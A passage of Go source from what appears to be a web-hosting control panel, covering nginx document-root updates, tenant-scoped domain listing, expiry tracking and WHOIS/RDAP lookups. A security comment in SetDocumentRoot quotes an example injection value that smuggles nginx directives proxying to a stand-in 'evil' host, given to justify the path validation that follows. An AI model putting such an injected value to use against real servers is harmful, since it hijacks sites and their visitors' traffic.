// failure the agent restores the previous config so the public site
// stays up; we surface that error and skip the mongo write so the
// stored value continues to match what's actually on disk.
//
// Survives server-to-server transfer via the transfer pipeline's
// healMissingVhosts (also patched in 3.1.83 to forward d.DocumentRoot).
func (s *DomainService) SetDocumentRoot(ctx context.Context, id string, docRoot string) error {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return fmt.Errorf("domain not found: %w", err)
	}
	docRoot = strings.TrimSpace(docRoot)
	if docRoot != "" {
		if !strings.HasPrefix(docRoot, "/") {
			return fmt.Errorf("document_root must be an absolute path (e.g. /home/user/laravel-app/public)")
		}
		// Security (audit §8): docRoot is written verbatim into the nginx `root`
		// directive. Without a charset gate a value like
		// `/home/u/pub; } location / { proxy_pass http://evil; }` (or one with a
		// newline) injects additional nginx directives — nginx -t would still
		// accept a well-formed payload. Restrict to a safe absolute-path charset.
		if !validator.IsSafeAbsPath(docRoot) {
			return fmt.Errorf("document_root contains invalid characters; only letters, digits, '/', '.', '-' and '_' are allowed")
		}
	}
	vhostCfg := &agent.VhostConfig{
		Domain:       domain.Domain,
		User:         domain.User,
		PHPVersion:   domain.PHPVersion,
		DocumentRoot: docRoot, // empty → CreateVhost fills the default
	}
	if domain.SSLActive {
		if err := agent.CreateVhostWithSSL(ctx, vhostCfg); err != nil {
			return fmt.Errorf("failed to rewrite SSL vhost: %w", err)
		}
	} else {
		if err := agent.CreateVhost(ctx, vhostCfg); err != nil {
			return fmt.Errorf("failed to rewrite vhost: %w", err)
		}
	}
	col := s.db.Collection(database.ColDomains)
	_, err = col.UpdateOne(ctx, bson.M{"_id": domain.ID}, bson.M{
		"$set": bson.M{"document_root": docRoot, "updated_at": time.Now()},
	})
	return err
}

func (s *DomainService) GetStats(ctx context.Context, id string) (map[string]interface{}, error) {
	domain, err := s.GetByID(ctx, id)
	if err != nil {
		return nil, fmt.Errorf("domain not found: %w", err)
	}

	stats := map[string]interface{}{
		"domain": domain.Domain,
		"user":   domain.User,
		"status": domain.Status,
	}

	// Count associated resources
	appCount, _ := s.db.Collection(database.ColApps).CountDocuments(ctx, bson.M{"domain": domain.Domain})
	dbCount, _ := s.db.Collection(database.ColDatabases).CountDocuments(ctx, bson.M{"domain": domain.Domain})
	mailCount, _ := s.db.Collection(database.ColMailboxes).CountDocuments(ctx, bson.M{"domain": domain.Domain})
	stats["apps"] = appCount
	stats["databases"] = dbCount
	stats["email_accounts"] = mailCount

	// Get disk usage for the domain directory
	result, err := agent.RunCommand(ctx, "du", "-sm", fmt.Sprintf("/home/%s/domains/%s", domain.User, domain.Domain))
	if err == nil {
		parts := strings.Fields(result.Output)
		if len(parts) > 0 {
			stats["disk_usage_mb"] = parts[0]
		}
	}

	return stats, nil
}

// ListByUser returns domains visible to the caller from the cpanel /
// user-panel side. Previously this filtered by `user == <hex ObjectID>`
// which never matched anything — the domains.user field stores the Linux
// username (e.g. "jagoanaandadhaii"), not an ObjectID, so vendors saw an
// empty list even when WHM had assigned domains to them.
//
// Now we reuse the same tenant scoping as the WHM List method: the
// InjectScope middleware attaches a CallerScope to ctx and ApplyTo
// rewrites the filter to match every domains.user that belongs to the
// caller's tenant (their own username, plus any tenant child they own).
// userID is kept in the signature for API stability but is unused — the
// auth/tenant context on ctx is the source of truth.
func (s *DomainService) ListByUser(ctx context.Context, userID string, page, limit int) ([]models.Domain, int64, error) {
	col := s.db.Collection(database.ColDomains)
	filter := bson.M{}

	if scope := GetCallerScope(ctx); scope != nil {
		filter = scope.ApplyTo(ctx, s.db, "user", filter)
	} else {
		// Fallback for calls outside the normal middleware chain (tests,
		// migrations). Look up the caller's username from their user_id
		// and filter by that. Keeps the function usable standalone.
		if userID != "" {
			if oid, err := primitive.ObjectIDFromHex(userID); err == nil {
				var u models.User
				if err := s.db.Collection(database.ColUsers).FindOne(ctx, bson.M{"_id": oid}).Decode(&u); err == nil && u.Username != "" {
					filter["user"] = u.Username
				}
			}
		}
	}

	total, err := col.CountDocuments(ctx, filter)
	if err != nil {
		return nil, 0, err
	}

	skip := int64((page - 1) * limit)
	opts := options.Find().SetSkip(skip).SetLimit(int64(limit)).SetSort(bson.D{{Key: "created_at", Value: -1}})
	cursor, err := col.Find(ctx, filter, opts)
	if err != nil {
		return nil, 0, err
	}
	defer cursor.Close(ctx)

	var domains []models.Domain
	if err := cursor.All(ctx, &domains); err != nil {
		return nil, 0, err
	}
	if domains == nil {
		domains = []models.Domain{}
	}
	// Hierarchical re-sort: apex first, then its subdomains immediately
	// underneath. Operators see apex example.com → app.example.com →
	// api.app.example.com grouped together rather than the creation-
	// time jumble where children show above their parent because the
	// operator added them later. Re-sort is stable so domains that
	// hash to the same reverse-label key (shouldn't happen — domain
	// is uniquely indexed — but defensive) keep their creation order.
	SortDomainsHierarchical(domains)
	return domains, total, nil
}

// ----------------------------------------------------------------------
// Registration / whois — domain purchase + expiry tracking
// ----------------------------------------------------------------------

// parseFlexibleDate turns an operator-entered date string into a Time
// parseFlexibleDate accepts pretty much every date shape WHOIS servers
// (and HTML5 <input type=date>) actually emit and returns a *time.Time
// pointer. Real-world WHOIS responses are inconsistent enough that a
// narrow list of layouts quietly dropped perfectly good dates on the
// floor — the fix reported on this session ("data from whois, not to
// save") was exactly that symptom for TLDs emitting 17-Apr-2026 or
// 2026.04.17. Empty or unparseable strings still return nil so the
// caller can leave the existing DB value untouched.
func parseFlexibleDate(s string) *time.Time {
	s = strings.TrimSpace(s)
	if s == "" {
		return nil
	}
	// Strip trailing noise some registries append ("(GMT)", "UTC",
	// timezone annotations, etc.) — the leading date shape is the only
	// part we actually care about.
	if i := strings.Index(s, " ("); i > 0 {
		s = s[:i]
	}
	layouts := []string{
		// ISO / HTML5 input formats
		"2006-01-02",
		time.RFC3339,
		time.RFC3339Nano,
		"2006-01-02T15:04:05Z",
		"2006-01-02T15:04:05-0700",
		"2006-01-02 15:04:05",
		// Slash-separated variants
		"2006/01/02",
		"2006/01/02 15:04:05",
		"01/02/2006",
		"02/01/2006",
		// Dot-separated (Eastern European / some Asian registries)
		"2006.01.02",
		"02.01.2006",
		// Dashed with month names (.uk, Nominet)
		"2-Jan-2006",
		"02-Jan-2006",
		"2-January-2006",
		"02-January-2006",
		// Spaced with month names (.de, .fr occasionally)
		"2 Jan 2006",
		"02 Jan 2006",
		"2 January 2006",
		"02 January 2006",
		// Reverse human-readable (some IANA outputs)
		"Jan 2, 2006",
		"January 2, 2006",
	}
	for _, layout := range layouts {
		if t, err := time.Parse(layout, s); err == nil {
			return &t
		}
	}
	return nil
}

// UpdateRegistration patches just the registrar / purchase / expiry /
// auto-renew / nameservers fields on an existing domain. Ignores every
// other field on the request so this endpoint stays narrow and can't
// accidentally reset PHP version or resource limits.
func (s *DomainService) UpdateRegistration(ctx context.Context, id string, req *models.UpdateRegistrationRequest) (*models.Domain, error) {
	oid, err := primitive.ObjectIDFromHex(id)
	if err != nil {
		return nil, fmt.Errorf("invalid domain id")
	}
	// Tenant guard: a vendor calling /cpanel/domains/:id/registration
	// can only edit registration on domains they own. Without this the
	// service blindly UpdateById'd, which would let a vendor pass any
	// other tenant's domain id and rewrite their registrar/expiry.
	// GetByID applies the standard scope check (vendor_owner bypasses
	// it via constants.IsTenantScoped).
	if _, gerr := s.GetByID(ctx, id); gerr != nil {
		return nil, fmt.Errorf("domain not found")
	}
	col := s.db.Collection(database.ColDomains)
	set := bson.M{"updated_at": time.Now()}
	set["registrar"] = strings.TrimSpace(req.Registrar)
	set["registered_on"] = parseFlexibleDate(req.RegisteredOn)
	set["expires_on"] = parseFlexibleDate(req.ExpiresOn)
	if req.AutoRenew != nil {
		set["auto_renew"] = *req.AutoRenew
	}
	if req.Nameservers != nil {
		set["nameservers"] = req.Nameservers
	}

	res, err := col.UpdateByID(ctx, oid, bson.M{"$set": set})
	if err != nil {
		return nil, err
	}
	if res.MatchedCount == 0 {
		return nil, fmt.Errorf("domain not found")
	}
	var out models.Domain
	if err := col.FindOne(ctx, bson.M{"_id": oid}).Decode(&out); err != nil {
		return nil, err
	}
	return &out, nil
}

// ExpiringSoon returns domains whose ExpiresOn falls within `days` from
// now, sorted by nearest expiry. Tenant scope is applied so vendors
// only see their own domains in the dashboard widget; platform owner
// sees everything.
func (s *DomainService) ExpiringSoon(ctx context.Context, days int) ([]models.Domain, error) {
	if days <= 0 {
		days = 30
	}
	cutoff := time.Now().Add(time.Duration(days) * 24 * time.Hour)
	col := s.db.Collection(database.ColDomains)
	filter := bson.M{
		"expires_on": bson.M{"$ne": nil, "$lte": cutoff},
	}
	if scope := GetCallerScope(ctx); scope != nil {
		filter = scope.ApplyTo(ctx, s.db, "user", filter)
	}
	opts := options.Find().SetSort(bson.M{"expires_on": 1}).SetLimit(100)
	cur, err := col.Find(ctx, filter, opts)
	if err != nil {
		return nil, err
	}
	defer cur.Close(ctx)
	var out []models.Domain
	if err := cur.All(ctx, &out); err != nil {
		return nil, err
	}
	if out == nil {
		out = []models.Domain{}
	}
	return out, nil
}

// ExpiringBucketCounts returns the number of visible domains whose
// expiry falls within each canonical bucket (60, 45, 30, 15, 7, 5,
// 4, 3, 2, 1 — see services.ExpiryBuckets). Drives the filter-pill
// counts on the dashboard "Domains Expiring Soon" widget.
//
// Buckets are CUMULATIVE — the 60-day bucket counts every domain
// expiring within 60 days INCLUDING the ones inside the 30 / 15 / 7
// buckets. Operators reading the widget see "60: 12 · 30: 5 · 7: 1"
// and immediately understand "12 domains need attention in the next
// 60 days, 5 of them are inside the next 30 days, 1 is inside a
// week" without doing the subtraction in their head.
//
// Tenant scope is applied so vendors only see their own counts;
// platform owner sees everything.
func (s *DomainService) ExpiringBucketCounts(ctx context.Context, buckets []int) (map[int]int, error) {
	col := s.db.Collection(database.ColDomains)
	baseFilter := bson.M{"expires_on": bson.M{"$ne": nil}}
	if scope := GetCallerScope(ctx); scope != nil {
		baseFilter = scope.ApplyTo(ctx, s.db, "user", baseFilter)
	}

	now := time.Now()
	out := make(map[int]int, len(buckets))
	for _, b := range buckets {
		if b <= 0 {
			continue
		}
		cutoff := now.Add(time.Duration(b) * 24 * time.Hour)
		f := bson.M{}
		for k, v := range baseFilter {
			f[k] = v
		}
		// Merge the expires_on $ne with the per-bucket $gte/$lte. We
		// also bound the lower side to NOW so an already-expired
		// domain doesn't get counted in every bucket and inflate the
		// numbers.
		f["expires_on"] = bson.M{"$ne": nil, "$gte": now, "$lte": cutoff}
		n, err := col.CountDocuments(ctx, f)
		if err != nil {
			return nil, err
		}
		out[b] = int(n)
	}
	return out, nil
}

// WhoisResult is the parsed subset we expose to the UI; Raw is the
// unparsed response so admins can inspect when the parser misses a
// field on a less-common TLD.
type WhoisResult struct {
	Registrar    string    `json:"registrar"`
	RegisteredOn string    `json:"registered_on"`
	ExpiresOn    string    `json:"expires_on"`
	Nameservers  []string  `json:"nameservers"`
	Raw          string    `json:"raw"`
	FetchedAt    time.Time `json:"fetched_at"`
}

var (
	whoisRegistrarRe = regexp.MustCompile(`(?i)(?:Registrar|Sponsoring Registrar):\s*(.+)`)
	whoisCreatedRe   = regexp.MustCompile(`(?i)(?:Creation Date|Registered On|Created On|Created|Domain Registration Date):\s*(.+)`)
	whoisExpiryRe    = regexp.MustCompile(`(?i)(?:Registry Expiry Date|Registrar Registration Expiration Date|Expiration Date|Expires On|Expiry Date|Renewal Date):\s*(.+)`)
	whoisNSRe        = regexp.MustCompile(`(?i)(?:Name Server|Nserver|Nameserver):\s*(\S+)`)
)

// WhoisLookup resolves registrar / created / expiry / nameservers for
// a domain. RDAP first (HTTPS + structured JSON, RFC 9224 — works for
// every gTLD and the modern CC-TLDs including .in), system `whois`
// fallback for the few TLDs that haven't published RDAP yet (and so
// our regex parser can keep doing what it always did for them).
//
// The fallback ordering matters because the user-reported regression
// — `.in` whois returning empty on this box — is exactly the case
// RDAP fixes. RDAP also removes the package-installed-but-blocked
// failure mode where a firewall blocks port 43 (whois) but allows
// 443 outbound; RDAP rides 443 like every other API call.
func (s *DomainService) WhoisLookup(ctx context.Context, domain string) (*WhoisResult, error) {
	domain = strings.ToLower(strings.TrimSpace(domain))
	if domain == "" {
		return nil, fmt.Errorf("domain is required")
	}

	// 1. RDAP. Returns nil error on a successful structured fetch even
	//    if some fields came back empty — TLD coverage is what we
	//    care about, not field completeness.
	if w, err := rdapLookup(ctx, domain); err == nil && w != nil {
		return w, nil
	}

	// 2. Fall back to system whois.
	if _, err := agent.RunCommand(ctx, "which", "whois"); err != nil {
		return nil, fmt.Errorf("whois command not available on this server — install the `whois` package, or note that the registry's RDAP service was unreachable")
	}
	res, err := agent.RunCommand(ctx, "whois", domain)
	if err != nil || res == nil {
		return nil, fmt.Errorf("whois lookup failed")
	}
	raw := res.Output

	firstMatch := func(re *regexp.Regexp) string {
		m := re.FindStringSubmatch(raw)
		if len(m) < 2 {
			return ""
		}
		return strings.TrimSpace(m[1])
	}
	nsMatches := whoisNSRe.FindAllStringSubmatch(raw, -1)
	seen := map[string]bool{}
	var ns []string
	for _, m := range nsMatches {
		host := strings.ToLower(strings.TrimSpace(m[1]))
		if host == "" || seen[host] {
			continue
		}
		seen[host] = true
		ns = append(ns, host)
	}

	return &WhoisResult{
		Registrar:    firstMatch(whoisRegistrarRe),
		RegisteredOn: firstMatch(whoisCreatedRe),
		ExpiresOn:    firstMatch(whoisExpiryRe),
		Nameservers:  ns,
		Raw:          raw,
		FetchedAt:    time.Now(),
	}, nil
}

// ---------------------------------------------------------------------------
// RDAP — modern HTTPS+JSON replacement for whois (RFC 9224)
// ---------------------------------------------------------------------------

// rdapBootstrap is IANA's mapping of TLDs → authoritative RDAP server
// URLs. Cached for 24 hours since it changes only when a registry
// flips RDAP servers (rare). Refresh on first use after expiry.
type rdapBootstrap struct {
	// Services is the raw `[ [tlds...], [urls...] ] ` array IANA
	// publishes. We rebuild a flat tld→url map after fetch.
	Services [][][]string `json:"services"`

	tldMap   map[string]string
	loadedAt time.Time
}

var (
	rdapBootstrapMu  sync.Mutex
	rdapBootstrapVal *rdapBootstrap
)

// rdapResponse is the subset of an RDAP `domain` response we read.
// Spec: https://datatracker.ietf.org/doc/html/rfc9083
type rdapResponse struct {
	Events []struct {
		EventAction string `json:"eventAction"` // "registration", "expiration", ...
		EventDate   string `json:"eventDate"`   // RFC 3339
	} `json:"events"`
	Entities []struct {
		Roles      []string          `json:"roles"` // includes "registrar"
		VCardArray []json.RawMessage `json:"vcardArray"`
		PublicIDs  []struct {
			Type       string `json:"type"`
			Identifier string `json:"identifier"`
		} `json:"publicIds"`
	} `json:"entities"`
	Nameservers []struct {
		LDHName string `json:"ldhName"`
	} `json:"nameservers"`
}

// rdapLookup hits the authoritative RDAP server for the domain's TLD
// and converts the JSON into a WhoisResult. Returns (nil, error) on
// any of: bootstrap unreachable, TLD not on RDAP, server 4xx/5xx,
// JSON parse failure. Caller falls back to whois on error.
func rdapLookup(ctx context.Context, domain string) (*WhoisResult, error) {
	tld := domainTLD(domain)
	if tld == "" {
		return nil, fmt.Errorf("no TLD")
	}
	server, err := rdapServerForTLD(ctx, tld)
	if err != nil {
		return nil, err
	}
	endpoint := strings.TrimRight(server, "/") + "/domain/" + domain

	reqCtx, cancel := context.WithTimeout(ctx, 12*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(reqCtx, "GET", endpoint, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Accept", "application/rdap+json")
	req.Header.Set("User-Agent", "BetazenServerPanel/RDAP")

	client := &http.Client{Timeout: 15 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return nil, fmt.Errorf("rdap %s: HTTP %d", server, resp.StatusCode)
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20)) // 1 MB cap
	if err != nil {
		return nil, err
	}

	var doc rdapResponse
	if err := json.Unmarshal(body, &doc); err != nil {
		return nil, err
	}

	out := &WhoisResult{
		Raw:       string(body),
		FetchedAt: time.Now(),
	}
	for _, e := range doc.Events {
		switch strings.ToLower(e.EventAction) {
		case "registration":
			out.RegisteredOn = e.EventDate
		case "expiration":
			out.ExpiresOn = e.EventDate
		}
	}
	for _, ent := range doc.Entities {
		isRegistrar := false
		for _, r := range ent.Roles {
			if strings.EqualFold(r, "registrar") {
				isRegistrar = true
				break
			}
		}
		if !isRegistrar {
			continue
		}
		// Prefer the vCard FN ("formatted name") field, fall back to
		// the publicIDs identifier (the IANA registrar ID — useful in
		// the UI when the FN happens to be missing).
		if name := vcardFN(ent.VCardArray); name != "" {
			out.Registrar = name
		} else if len(ent.PublicIDs) > 0 {
			out.Registrar = ent.PublicIDs[0].Identifier
		}
	}
	seen := map[string]bool{}
	for _, ns := range doc.Nameservers {
		host := strings.ToLower(strings.TrimSpace(ns.LDHName))
		if host == "" || seen[host] {
			continue
		}
		seen[host] = true
		out.Nameservers = append(out.Nameservers, host)
	}
	// If RDAP responded but nothing useful was parsed (very unusual TLD
	// shape), let the caller fall back to whois.
	if out.Registrar == "" && out.RegisteredOn == "" && out.ExpiresOn == "" && len(out.Nameservers) == 0 {
		return nil, fmt.Errorf("rdap returned no parseable fields")
	}
	return out, nil
}

// domainTLD returns the last label of the domain, lower-cased — `.in`
// for `iafoundation.in`, `.com` for `betazeninfotech.com`. Multi-part
// TLDs like `.co.uk` resolve to just `uk` here, which is fine because
// IANA's bootstrap maps `uk` directly to Nominet's RDAP server.
func domainTLD(domain string) string {
	domain = strings.TrimSuffix(strings.ToLower(strings.TrimSpace(domain)), ".")
	if domain == "" {
		return ""
	}
	if i := strings.LastIndex(domain, "."); i >= 0 {
		return domain[i+1:]
	}
	return ""
}

// rdapServerForTLD pulls the authoritative RDAP server URL for `tld`
// from the cached IANA bootstrap, refreshing it when older than 24h.
// Falls back to a public bootstrap mirror at `rdap.org` when IANA's
// own data file can't be fetched (very rare; usually means egress
// firewall blocks).
func rdapServerForTLD(ctx context.Context, tld string) (string, error) {
	rdapBootstrapMu.Lock()
	defer rdapBootstrapMu.Unlock()

	if rdapBootstrapVal == nil || time.Since(rdapBootstrapVal.loadedAt) > 24*time.Hour {
		bs, err := fetchRDAPBootstrap(ctx)
		if err != nil {
			// Last-resort universal redirector. rdap.org runs a public
			// RFC 9224 implementation that 302's to the right server.
			return "https://rdap.org", nil
		}
		rdapBootstrapVal = bs
	}
	if url, ok := rdapBootstrapVal.tldMap[tld]; ok && url != "" {
		return url, nil
	}
	// TLD not in IANA's bootstrap (some CC-TLDs lag). Let rdap.org try.
	return "https://rdap.org", nil
}

// fetchRDAPBootstrap downloads + parses IANA's dns.json registry.
func fetchRDAPBootstrap(ctx context.Context) (*rdapBootstrap, error) {
	reqCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(reqCtx, "GET",
		"https://data.iana.org/rdap/dns.json", nil)
	if err != nil {
		return nil, err
	}
	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return nil, fmt.Errorf("iana rdap bootstrap: HTTP %d", resp.StatusCode)
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 4<<20))
	if err != nil {
		return nil, err
	}
	bs := &rdapBootstrap{}
	if err := json.Unmarshal(body, bs); err != nil {
		return nil, err
	}
	bs.tldMap = make(map[string]string, 1500)
	for _, svc := range bs.Services {
		if len(svc) < 2 {
			continue
		}
		tlds := svc[0]
		urls := svc[1]
		if len(urls) == 0 {
			continue
		}
		// Pick the first HTTPS URL when one exists; otherwise the
		// first URL of any scheme.
		pick := ""
		for _, u := range urls {
			if strings.HasPrefix(u, "https://") {
				pick = u
				break
			}
		}
		if pick == "" {
			pick = urls[0]
		}
		for _, tld := range tlds {
			bs.tldMap[strings.ToLower(strings.TrimSpace(tld))] = pick
		}
	}
	bs.loadedAt = time.Now()
	return bs, nil
}

// vcardFN extracts the "FN" (formatted name) field from an RDAP
// vCardArray. The shape is jCard (RFC 7095): the first element is
// the literal string "vcard", followed by an array of property
// triples ["fn", {}, "text", "Registrar Name"]. Returns "" when the
// FN can't be located — caller falls back to publicIDs.
func vcardFN(arr []json.RawMessage) string {
	if len(arr) < 2 {
		return ""
	}
	// The second element is the property array. Decode it as
	// [][]json.RawMessage so we can scan property names without
	// type-asserting deeply nested mixed slices.
	var props [][]json.RawMessage
	if err := json.Unmarshal(arr[1], &props); err != nil {
		return ""
	}
	for _, p := range props {
		if len(p) < 4 {
			continue
		}
		var name string
		if err := json.Unmarshal(p[0], &name); err != nil {
			continue
		}
		if !strings.EqualFold(name, "fn") {
			continue
		}
		var val string
		if err := json.Unmarshal(p[3], &val); err == nil {
			return val
		}
	}
	return ""
}
